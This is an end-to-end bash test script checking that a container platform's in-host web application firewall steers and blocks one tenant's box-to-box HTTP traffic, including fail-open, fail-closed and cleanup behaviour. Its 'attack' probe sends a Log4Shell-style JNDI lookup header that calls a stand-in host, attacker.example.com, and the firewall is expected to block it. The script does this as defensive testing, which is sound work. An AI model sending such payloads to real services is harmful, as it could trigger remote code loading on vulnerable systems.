#!/usr/bin/env bash
#
# waf-inhost-e2e.sh — #4084 (#662 criterion 1, box-to-box): a real daemon
# steers one tenant's box-to-box HTTP through `containarium waf serve` and
# leaves everything else alone.
#
# Preconditions (.github/workflows/waf-inhost-e2e.yml sets them up; the script
# changes services and WAF policies, so do not run it on a host that matters):
#   - the daemon running with the netpolicy eBPF object and
#     CONTAINARIUM_NETWORK_POLICY_ENFORCE=1, tenant guard at its default;
#   - containarium-waf.service installed and not running;
#   - four running boxes: alice-container and alice2-container (tenant alice),
#     bob-container and bob2-container (tenant bob), with python3;
#   - bridge-nf-call-iptables=1.
#
# Environment: SERVER, CONTAINARIUM_TOKEN, CONTAINARIUM_HTTP=true,
# CONTAINARIUM_CLI (default /tmp/containarium). Prints one PASS line per
# assertion and stops at the first failure.

set -euo pipefail

CLI=${CONTAINARIUM_CLI:-/tmp/containarium}
: "${SERVER:?SERVER (daemon HTTP address) is required}"
: "${CONTAINARIUM_TOKEN:?CONTAINARIUM_TOKEN (admin token) is required}"
PORT=8680  # flagged
OTHER=8681 # never flagged

step() { echo; echo "=== $* ==="; }
fail() { echo "FAIL: $*"; exit 1; }
pass() { echo "PASS: $*"; }
cli() { "$CLI" --server "$SERVER" "$@"; }

ip_of() {
  sudo incus list "^$1\$" --format json |
    jq -r '.[0].state.network.eth0.addresses[] | select(.family == "inet") | .address'
}

# probe <from-box> <ip> <port> <benign|attack> — prints "<status> <body>", or
# "refused" when no connection can be made.
probe() {
  sudo incus exec "$1" -- python3 - "$2" "$3" "$4" <<'PY'
import socket, sys
ip, port, kind = sys.argv[1], int(sys.argv[2]), sys.argv[3]
s = socket.socket()
s.settimeout(5)
try:
    s.connect((ip, port))
except OSError:
    print("refused")
    sys.exit(0)
extra = "X-Api-Version: ${jndi:ldap://attacker.example.com/a}\r\n" if kind == "attack" else ""
s.sendall(("GET / HTTP/1.1\r\nHost: app.example.com\r\nUser-Agent: t\r\nConnection: close\r\n" + extra + "\r\n").encode())
data = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except OSError:
    pass
head, _, body = data.partition(b"\r\n\r\n")
parts = head.split()
print("%s %s" % (parts[1].decode(), body.decode(errors="replace").split("\n")[0]) if len(parts) > 1 else "no-answer")
PY
}

# expect <what> <want-regex> <from> <ip> <port> <kind>
expect() {
  local what=$1 want=$2 got
  shift 2
  got=$(probe "$@")
  [[ "$got" =~ ^($want)$ ]] || fail "$what: got '$got', want '$want'"
  pass "$what: $got"
}

# eventually <what> <want-regex> <from> <ip> <port> <kind> — the daemon acts on
# its next reconcile (10 s).
eventually() {
  local what=$1 want=$2 got=""
  shift 2
  for _ in $(seq 1 45); do
    got=$(probe "$@")
    if [[ "$got" =~ ^($want)$ ]]; then
      pass "$what: $got"
      return
    fi
    sleep 2
  done
  fail "$what: still '$got' after 90s, want '$want'"
}

wait_status() { # wait_status <tenant> <intra-tenant state>
  local out=""
  for _ in $(seq 1 45); do
    out=$(cli waf status "$1")
    if grep -Eq "^intra-tenant: +$2\$" <<<"$out"; then
      pass "waf status $1: intra-tenant $2"
      return
    fi
    sleep 2
  done
  echo "$out"
  fail "waf status $1 never read '$2'"
}

step "boxes and their web servers"
A=alice-container A2=alice2-container B=bob-container B2=bob2-container
A_IP=$(ip_of $A) A2_IP=$(ip_of $A2) B_IP=$(ip_of $B) B2_IP=$(ip_of $B2)
GW=$(sudo incus exec $A -- ip -4 route show default | awk '{print $3; exit}')
for v in "$A_IP" "$A2_IP" "$B_IP" "$B2_IP" "$GW"; do [ -n "$v" ] || fail "a box or gateway address is missing"; done
SERVER_PY=$(mktemp)
cat >"$SERVER_PY" <<'PY'
import sys, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        body = ("peer=%s" % self.client_address[0]).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
servers = [ThreadingHTTPServer(("0.0.0.0", int(p)), H) for p in sys.argv[1:]]
for s in servers[1:]:
    threading.Thread(target=s.serve_forever, daemon=True).start()
servers[0].serve_forever()
PY
for c in $A2 $B2; do
  sudo incus file push --quiet "$SERVER_PY" "$c/root/web.py"
  sudo incus exec $c -- systemd-run --quiet --unit=lane-web python3 /root/web.py $PORT $OTHER
done
rm -f "$SERVER_PY"

step "control: no WAF policy, the attack reaches the service"
# The tenant guard admits alice2 on its next pass; wait for the plain path.
eventually "control alice -> alice2" "200 peer=$A_IP" $A "$A2_IP" $PORT attack
eventually "control bob -> bob2" "200 peer=$B_IP" $B "$B2_IP" $PORT attack
expect "control cross-tenant is denied" "refused" $B "$A2_IP" $PORT benign

step "alice opts in (block, fail open); bob does not"
sudo systemctl start containarium-waf.service
cli waf set alice --mode block --intra-port $PORT
wait_status alice applied
expect "alice -> alice2, attack is blocked" "403 .*" $A "$A2_IP" $PORT attack
expect "alice -> alice2, benign goes through the WAF" "200 peer=$GW" $A "$A2_IP" $PORT benign
expect "alice -> alice2, unflagged port stays direct" "200 peer=$A_IP" $A "$A2_IP" $OTHER attack
expect "bob -> bob2 stays direct" "200 peer=$B_IP" $B "$B2_IP" $PORT attack
expect "cross-tenant is still denied" "refused" $B "$A2_IP" $PORT benign
sudo journalctl -u containarium-waf.service -o cat --no-pager | grep -q 'network_policy.waf_block' ||
  fail "the WAF process logged no waf_block"
pass "the WAF process logged the block"

step "the WAF process stops: failure mode open"
sudo systemctl stop containarium-waf.service
eventually "open: alice -> alice2 goes direct" "200 peer=$A_IP" $A "$A2_IP" $PORT attack
wait_status alice degraded

step "failure mode closed"
cli waf set alice --mode block --failure-mode closed --intra-port $PORT
eventually "closed: alice -> alice2 is refused" "refused" $A "$A2_IP" $PORT benign
expect "closed: the unflagged port still works" "200 peer=$A_IP" $A "$A2_IP" $OTHER benign
expect "closed: bob is unaffected" "200 peer=$B_IP" $B "$B2_IP" $PORT benign
sudo systemctl start containarium-waf.service
eventually "closed, WAF back: attack is blocked" "403 .*" $A "$A2_IP" $PORT attack
wait_status alice applied

step "removing the policy removes steering"
cli waf delete alice
eventually "deleted: alice -> alice2 is direct" "200 peer=$A_IP" $A "$A2_IP" $PORT attack
sudo systemctl stop containarium-waf.service
expect "deleted: nothing depends on the WAF process" "200 peer=$A_IP" $A "$A2_IP" $PORT attack

step "stopping the daemon removes the host plumbing"
sudo nft list table ip containarium_waf >/dev/null || fail "no containarium_waf table while the daemon runs"
sudo pkill -TERM -f "[c]ontainarium daemon" || fail "no daemon to stop"
gone=""
for _ in $(seq 1 30); do
  if ! sudo nft list table ip containarium_waf >/dev/null 2>&1 &&
    ! ip rule show | grep -q 'fwmark 0x20000000'; then
    gone=yes
    break
  fi
  sleep 2
done
[ -n "$gone" ] || { sudo nft list ruleset; ip rule show; fail "the nft table or fwmark rule outlived the daemon"; }
pass "nft table and fwmark rule removed"
expect "daemon stopped: alice -> alice2 is direct" "200 peer=$A_IP" $A "$A2_IP" $PORT benign
